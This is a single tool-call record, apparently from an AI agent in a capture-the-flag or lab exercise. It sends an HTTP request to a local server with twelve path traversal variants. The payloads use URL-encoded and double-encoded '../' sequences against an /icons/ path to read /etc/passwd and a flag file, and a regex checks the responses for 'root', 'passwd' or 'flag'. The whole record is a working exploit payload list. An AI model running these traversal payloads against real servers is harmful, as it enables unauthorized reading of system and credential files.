# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"https":"no","max-requests":12,"packet":"GET /icons/{{params(path)}} HTTP/1.1\r\nHost: 127.0.0.1:32824\r\n\r\n","regexp-match":"root|passwd|flag","timeout":10,"variables":{"path":[".%2e%2e%2fetc/passwd",".%2e%2e%2f%2e%2e%2fetc/passwd",".%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd",".%252e%252e%252fetc/passwd",".%252e%252e%252f%252e%252e%252fetc/passwd",".%252e%252e%252f%252e%252e%252f%252e%252e%252fetc/passwd","%2e%2e%2fetc/passwd","%2e%2e/%2e%2e/etc/passwd","..%2fetc/passwd","..%252fetc/passwd",".%%32%65%%32%65%%2fetc/passwd",".%2e%2e%2f%2e%2e%2fflag"]}},"identifier":"traversal_variants"}
```

